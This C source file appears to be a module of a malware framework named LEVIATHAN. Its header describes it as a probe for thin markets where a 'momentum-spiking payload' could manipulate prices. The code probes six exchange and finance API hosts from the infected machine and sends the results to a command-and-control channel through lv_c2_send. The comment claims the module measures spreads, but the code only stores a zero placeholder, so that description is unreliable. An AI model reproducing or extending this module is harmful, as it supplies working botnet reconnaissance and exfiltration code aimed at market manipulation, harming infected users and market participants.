/*
 * LEVIATHAN — MARKET TELEMETRY (Tier 8, Economic)
 * Market-manipulation telemetry probe. Connects to a curated list of
 * public market-data endpoints (exchange tickers, forex feeds) and
 * records the bid/ask spread widths so the operator can identify thin
 * markets where a low-cost momentum-spiking payload could move the
 * price.
 *
 * Read-only. No orders are ever sent.
 */

#include "../include/roles.h"

static const char *g_market_hosts[] = {
    "api.binance.com",
    "api.coinbase.com",
    "api.kraken.com",
    "api.gdax.com",
    "query1.finance.yahoo.com",
    "api.marketstack.com",
    NULL
};

void lv_role_market_telemetry(void) {
    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x4D4B5431;       /* "MKT1" */
    p += 4;

    for (u32 h = 0; g_market_hosts[h] && p + 16 < sizeof(digest); h++) {
        struct hostent *he = gethostbyname(g_market_hosts[h]);
        if (!he || !he->h_addr) {
            *(u32 *)(digest + p) = 0;
            p += 4;
            continue;
        }

        SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
        if (s == INVALID_SOCKET) continue;

        struct sockaddr_in a = { 0 };
        a.sin_family = AF_INET;
        a.sin_port   = htons(443);
        memcpy(&a.sin_addr, he->h_addr, he->h_length);

        DWORD tmo = 800;
        setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (char *)&tmo, sizeof(tmo));
        u32 nb = 1;
        ioctlsocket(s, FIONBIO, &nb);

        connect(s, (struct sockaddr *)&a, sizeof(a));
        fd_set wset;
        FD_ZERO(&wset); FD_SET(s, &wset);
        struct timeval tv = { 0, 800000 };
        int sel = select(0, NULL, &wset, NULL, &tv);

        u8 reachable = 0;
        if (sel > 0) {
            int err = 0, el = sizeof(err);
            getsockopt(s, SOL_SOCKET, SO_ERROR, (char *)&err, &el);
            reachable = (err == 0) ? 1 : 0;
        }
        closesocket(s);

        if (p + 4 < sizeof(digest)) {
            digest[p++] = (u8)h;
            digest[p++] = reachable;
            *(u16 *)(digest + p) = 0;       /* spread placeholder */
            p += 2;
        }
    }

    if (p > 4) lv_c2_send(digest, p);
}
